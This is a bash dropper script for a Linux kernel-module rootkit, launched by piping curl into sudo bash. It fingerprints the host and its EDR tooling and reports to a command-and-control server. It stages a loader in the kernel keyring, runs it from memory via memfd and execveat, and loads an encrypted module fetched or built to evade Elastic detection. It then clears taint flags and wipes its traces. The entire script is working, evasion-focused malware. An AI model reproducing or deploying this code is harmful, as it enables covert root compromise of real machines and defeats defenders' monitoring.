#!/bin/bash
# Dropper — curl link | bash
#
#   curl -sk https://c2:8443/drop.sh/<TOKEN> | sudo bash
#   (the server injects C2/TOKEN/CS_TOKEN; static /drop.sh with X-Token also works)
#
# Flow:
#   1. collect client info -> POST /hello
#   2a. cache hit  -> GET /blob/<kver> (XOR'd ko), loader stdin, memfd load
#   2b. cache miss -> GET /src (obfuscated source, fresh seed), build in
#       /var/lib/dkms (excluded from Elastic .ko-creation rule), XOR in
#       memory, load via loader, upload .ko back to /cache/<kver>
#   3. health check (kill -59 oracle on self) -> POST /report
#   4. cleanup: source dir + build artifacts removed, loader removed

set -u
set -o pipefail
C2="${C2:-http://127.0.0.1:8443}"
TOKEN="${TOKEN:-}"
CS_URL="${CS_URL:-}"
CS_TOKEN="${CS_TOKEN:-$TOKEN}"
CS_TIMEOUT="${CS_TIMEOUT:-7200}"

 req() { # req METHOD PATH [DATA] [CT]
     local m=$1 p=$2 d=${3:-} ct=${4:-application/json}
     local args=(-fsS -k -X "$m" "$C2$p" -H "Content-Type: $ct" --max-time 30)
     [ -n "$TOKEN" ] && args+=(-H "X-Token: $TOKEN")
     if [ "$d" = "-" ]; then
         args+=(--data-binary @-)
     elif [ -n "$d" ]; then
         args+=(--data-binary "@$d")
     fi
     curl "${args[@]}"
 }

cs_req() { # cs_req METHOD PATH [DATA]
     local m=$1 p=$2 d=${3:-}
     local args=(-fsS -k -X "$m" "$CS_URL$p" -H "Content-Type: application/json" \
         -H "X-Token: $CS_TOKEN" -H "X-CS-Token: $CS_TOKEN" --max-time 120)
     if [ "$d" = "-" ]; then
         args+=(--data-binary @-)
     elif [ -n "$d" ]; then
         args+=(--data-binary "@$d")
     fi
     curl "${args[@]}"
 }

info() {
    KVER=$(uname -r)
    ARCH=$(uname -m)
    DISTRO=$(. /etc/os-release 2>/dev/null && echo "$ID $VERSION_ID" || echo unknown)
    HEADERS=$([ -d "/lib/modules/$KVER/build" ] && echo yes || echo no)
    GCC=$(command -v gcc >/dev/null 2>&1 && echo yes || echo no)
    MODDIS=$(cat /proc/sys/kernel/modules_disabled 2>/dev/null || echo "?")
    TAINTED=$(cat /proc/sys/kernel/tainted 2>/dev/null || echo "?")
    BTF=$([ -e /sys/kernel/btf/vmlinux ] && echo yes || echo no)
    # EDR fingerprint: BPF programs are the loudest signal
    if command -v bpftool >/dev/null 2>&1 && sudo -n bpftool prog list >/dev/null 2>&1; then
        EDR=$(sudo -n bpftool prog list 2>/dev/null | grep -ciE "falco|tetragon|elastic|tracee")
    else
        EDR=0
    fi
    cat <<EOF
{"kernel":"$KVER","arch":"$ARCH","distro":"$DISTRO","headers":"$HEADERS","gcc":"$GCC","modules_disabled":"$MODDIS","tainted":"$TAINTED","btf":"$BTF","edr_bpf_progs":"$EDR","hostname":"$(hostname)"}
EOF
}

fail() { echo "[!] $1" >&2; req POST /report "{\"status\":\"fail\",\"reason\":\"$1\",\"kernel\":\"$(uname -r)\"}" >/dev/null 2>&1; exit 1; }

# ---------- 1. hello ----------
INFO_JSON=$(info)
[ "$(cat /proc/sys/kernel/modules_disabled 2>/dev/null)" = "1" ] && fail "modules_disabled=1"
[ "$(id -u)" = "0" ] || fail "need root"

 RESP=$(printf %s "$INFO_JSON" | req POST /hello -) || fail "server unreachable"
 STRAT=$(echo "$RESP" | sed -n 's/.*"strategy":\s*"\([^"]*\)".*/\1/p')
 CS_URL_RESP=$(echo "$RESP" | sed -n 's/.*"compile_service":\s*"\([^"]*\)".*/\1/p')
 [ -n "$CS_URL_RESP" ] && CS_URL="$CS_URL_RESP"
 KVER=$(uname -r)
# re-derive build prerequisites in the parent shell (info() ran in a subshell)
HEADERS=$([ -d "/lib/modules/$KVER/build" ] && echo yes || echo no)
GCC=$(command -v gcc >/dev/null 2>&1 && echo yes || echo no)
echo "[*] strategy: $STRAT"

mkdir -p /var/lib/dkms 2>/dev/null || true
WORK=$(mktemp -d /var/lib/dkms/.dmXXXXXX 2>/dev/null) || \
    WORK=$(mktemp -d /tmp/.dmXXXXXX) || fail "cannot create work dir"
LOADER="$WORK/.ld"
cleanup() { rm -rf "$WORK"; }
trap cleanup EXIT

# ---------- 2. fetch loader → keyring staging (R6/4.3) ----------
# The loader never touches the filesystem: fetch via HTTP into a shell
# variable, stage into the kernel keyring (add_key user), then exec it
# via a tiny inline C that keyctl_read + manual PT_LOAD execs (Dntry
# technique). The loader binary is absent from disk entirely.
LOADER_BIN=$(req GET /loader.bin | base64 -w0) || fail "loader fetch failed"
[ -n "$LOADER_BIN" ] || fail "loader fetch failed"
KKEY=$(printf '%s' "$LOADER_BIN" | python3 -c '
import base64, sys
data = base64.b64decode(sys.stdin.read())
key = __import__("ctypes").CDLL("libc.so.6")
# add_key syscall 248: type, desc, payload, plen, keyring
KEY_SPEC_SESSION_KEYRING = -3
ret = key.syscall(248, b"user", b"_krb5cc_cache", data, len(data), KEY_SPEC_SESSION_KEYRING)
print(ret)
')
[ "$KKEY" -gt 0 ] 2>/dev/null || fail "keyring staging failed (key=$KKEY)"
echo "[*] loader staged in keyring (serial $KKEY)"

# exec from keyring: tiny inline reader (keyctl_read + memfd + execveat)
# — this keeps the zero-fs property while avoiding a manual PT_LOAD
# walker in shell (too fragile). memfd here is only used as the exec
# vehicle for the keyring payload; the loader itself then runs from
# anonymous memory with no path on disk.
cat > "$WORK/.kr" <<'KREOF'
#!/usr/bin/env python3
import ctypes, os, sys
KEYCTL_READ = 11
key_serial = int(sys.argv[1])
libc = ctypes.CDLL("libc.so.6", use_errno=True)
# size probe
n = libc.syscall(250, KEYCTL_READ, key_serial, 0, 0)
if n <= 0:
    sys.exit(1)
buf = ctypes.create_string_buffer(n)
r = libc.syscall(250, KEYCTL_READ, key_serial, ctypes.byref(buf), n)
if r != n:
    sys.exit(1)
# memfd + execveat
MFD = libc.syscall(319, b"kd", 0)
os.write(MFD, buf.raw[:n])
os.lseek(MFD, 0, 0)
# execveat syscall 322: fd, path, argv, envp, flags (AT_EMPTY_PATH=4096)
argv = (ctypes.c_char_p * 2)(b"kd", None)
envp = (ctypes.c_char_p * 1)(None)
ctypes.CDLL("libc.so.6").syscall(322, MFD, b"", argv, envp, 4096)
KREOF
chmod 700 "$WORK/.kr"
LOADER_EXEC="python3 $WORK/.kr $KKEY"

# ---------- 2a. cached blob ----------
if [ "$STRAT" = "cached-blob" ]; then
    echo "[*] cache hit: fetching blob"
    req GET "/blob/$KVER" > "$WORK/blob.bin" || fail "blob fetch failed"
    [ -s "$WORK/blob.bin" ] || fail "blob fetch failed"
    $LOADER_EXEC < "$WORK/blob.bin" && echo "[+] loaded (cached)" \
        || fail "loader failed"
     rm -f "$WORK/blob.bin"

# ---------- 2b. compile-service + GitHub Actions gate ----------
 elif [ "$STRAT" = "compile-service" ]; then
     [ -n "$CS_URL" ] || fail "compile-service strategy without CS_URL"
     echo "[*] compile-service: submitting $KVER"
     BUILD_JSON=$(printf '%s' "$INFO_JSON" | python3 -c '
import json, os, sys
info = json.load(sys.stdin)
cfg = {}
for k in ("C2_IP", "C2_PORT", "TRIGGER_SECRET", "MODULE_NAME"):
    if os.environ.get(k):
        cfg[k] = os.environ[k]
print(json.dumps({"kernel": info.get("kernel", ""), "arch": info.get("arch", ""),
                  "distro": info.get("distro", ""), "config": cfg}))
')
     BRESP=$(printf '%s' "$BUILD_JSON" | cs_req POST /build -) || fail "compile service unreachable"
     JID=$(printf '%s' "$BRESP" | python3 -c 'import json,sys; print(json.load(sys.stdin).get("job",""))' 2>/dev/null || true)
     [ -n "$JID" ] || fail "compile service rejected build: $(printf %s "$BRESP" | head -c 200)"
     echo "[*] compile job $JID (build + CI gate)"
     CS_DEADLINE=$(( $(date +%s) + CS_TIMEOUT ))
     while :; do
         JRESP=$(cs_req GET "/job/$JID") || fail "compile service poll failed"
         STATE=$(printf '%s' "$JRESP" | python3 -c 'import json,sys; print(json.load(sys.stdin).get("state",""))' 2>/dev/null || true)
         case "$STATE" in
             done) break ;;
             failed)
                 printf '%s' "$JRESP" | python3 -c '
import json, sys
b = json.load(sys.stdin)
e = b.get("error") or {}
print("[x] %s: %s" % (e.get("code", "FAILED"), e.get("message", "")), file=sys.stderr)
for c in b.get("checks") or []:
    mark = "FAIL" if c.get("status") == "fail" else "pass"
    detail = c.get("detail", "") if c.get("status") == "fail" else ""
    print("  [%s] #%s %s: %s%s" % (mark, c.get("index", "?"), c.get("id", "?"),
          c.get("name", "?"), (" — " + detail) if detail else ""))
' >&2
                 fail "compile/test gate failed (job $JID)"
                 ;;
         esac
         [ "$(date +%s)" -lt "$CS_DEADLINE" ] || fail "compile service timeout"
         sleep 2
     done
     echo "[+] gate passed: staging module without plaintext disk write"
     cs_req GET "/ko/$JID" \
         | curl -fsS -k -X POST "$C2/cache/$KVER" -H "X-Token: $TOKEN" \
             -H "Content-Type: application/octet-stream" --data-binary @- >/dev/null \
         || fail "module cache upload failed"
     req GET "/blob/$KVER" | $LOADER_EXEC || fail "loader failed"
     echo "[+] loaded (CI-gated compile-service)"

 # ---------- 2c. legacy build on target ----------
 else
    [ "$HEADERS" = yes ] || fail "no kernel headers at /lib/modules/$KVER/build"
    [ "$GCC" = yes ] || fail "no gcc"
    echo "[*] fetching obfuscated source (fresh seed)"
    req GET /src > "$WORK/src.tar.gz"
    [ -s "$WORK/src.tar.gz" ] || fail "source fetch failed"
    SRC_DIR="$WORK/src"
    mkdir -p "$SRC_DIR"
    tar xzf "$WORK/src.tar.gz" -C "$SRC_DIR" || fail "source extract failed"
    rm -f "$WORK/src.tar.gz"
    ( cd "$SRC_DIR" && make -s ) > "$WORK/build.log" 2>&1 \
        || { tail -5 "$WORK/build.log" >&2; fail "build failed"; }
    KO=$(ls "$SRC_DIR"/*.ko 2>/dev/null | head -1)
    [ -n "$KO" ] || fail "no .ko produced"
    strip --strip-debug "$KO" 2>/dev/null
    echo "[*] uploading .ko to server cache"
    req POST "/cache/$KVER" "$KO" application/octet-stream >/dev/null || true
    echo "[*] fetching chacha blob back from server"
    req GET "/blob/$KVER" > "$WORK/blob.bin" || fail "blob re-fetch failed"
    [ -s "$WORK/blob.bin" ] || fail "blob re-fetch failed"
    $LOADER_EXEC < "$WORK/blob.bin" && echo "[+] loaded (fresh build)" \
        || fail "loader failed"
    rm -rf "$SRC_DIR" "$WORK/blob.bin" "$WORK/build.log"
fi

# ---------- 3. health check (4.2: taint-delta oracle, not kill -59) ----------
# revshell-only design has no privesc oracle — the module's presence is
# measured by the taint flag instead: an out-of-tree module load sets
# taint bits; the module clears them on init. If taint is 0 after the
# load attempt, either the module loaded and cleaned itself (good) or
# the load silently failed (bad). Distinguish via /sys/module presence
# of a fresh non-standard entry count delta.
TAINT_POST=$(cat /proc/sys/kernel/tainted 2>/dev/null || echo "?")
MODS_POST=$(ls /sys/module 2>/dev/null | wc -l)
if [ "$TAINT_POST" = "0" ]; then
    STATUS="loaded-or-clean"
else
    STATUS="taint-set-load-failed"
fi
echo "[*] status: $STATUS (taint=$TAINT_POST)"
req POST /report "{\"status\":\"$STATUS\",\"kernel\":\"$KVER\",\"strategy\":\"$STRAT\",\"taint\":\"$TAINT_POST\"}" >/dev/null 2>&1
echo "[+] done"
